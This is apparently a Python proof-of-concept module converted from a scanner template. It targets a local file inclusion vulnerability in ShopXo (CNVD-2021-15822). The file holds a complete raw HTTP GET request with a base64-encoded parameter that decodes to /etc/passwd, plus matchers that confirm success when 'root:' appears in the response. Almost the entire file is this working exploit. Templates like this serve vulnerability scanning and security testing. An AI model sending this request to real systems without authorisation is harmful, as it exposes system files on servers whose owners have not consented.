# -*- coding: utf-8 -*-
# POC: ShopXo LFI (CNVD-2021-15822)  [severity: high]
# 源文件: 50 - T15.yml  (由 poc2py.py 从 YAML 精确转换, 1:1 镜像)
# Python 脚本 POC: vuln5.py 加载器 exec 后提取模块级 POC 字典, 语义与 YAML 完全一致
# 5 要素: info(名称/等级) / http[].method|path(目标) / payloads(载荷) /
#          http[].matchers(状态码/返回信息) / extractors(指纹提取)
POC = {'id': 'ShopXo-LFI-CNVD-2021-15822',
 'info': {'name': 'ShopXo LFI (CNVD-2021-15822)',
          'author': 'hacktifycs',
          'severity': 'high',
          'description': 'An adversary can perform a LFI',
          'reference': 'unknown',
          'tags': 'lfi,shopxo'},
 'requests': [{'raw': ['GET /public/index.php?s=/index/qrcode/download/url/L2V0Yy9wYXNzd2Q= '
                       'HTTP/1.1\n'
                       'Host: \n'
                       'User-Agent: Mozilla/5.0 (Macintosh; Intel Mac OS X 10.15; rv:87.0) '
                       'Gecko/20100101 Firefox/87.0\n'
                       'Accept: '
                       'text/html,application/xhtml+xml,application/xml;q=0.9,image/webp,*/*;q=0.8\n'
                       'Accept-Language: '
                       'zh-CN,zh;q=0.8,zh-TW;q=0.7,zh-HK;q=0.5,en-US;q=0.3,en;q=0.2\n'
                       'Accept-Encoding: gzip, deflate\n'
                       'Connection: close\n'
                       'Upgrade-Insecure-Requests: 1\n'
                       '\n'],
               'matchers-condition': 'and',
               'matchers': [{'type': 'regex', 'regex': ['root:'], 'part': 'body'},
                            {'type': 'status', 'status': [200]}]}]}
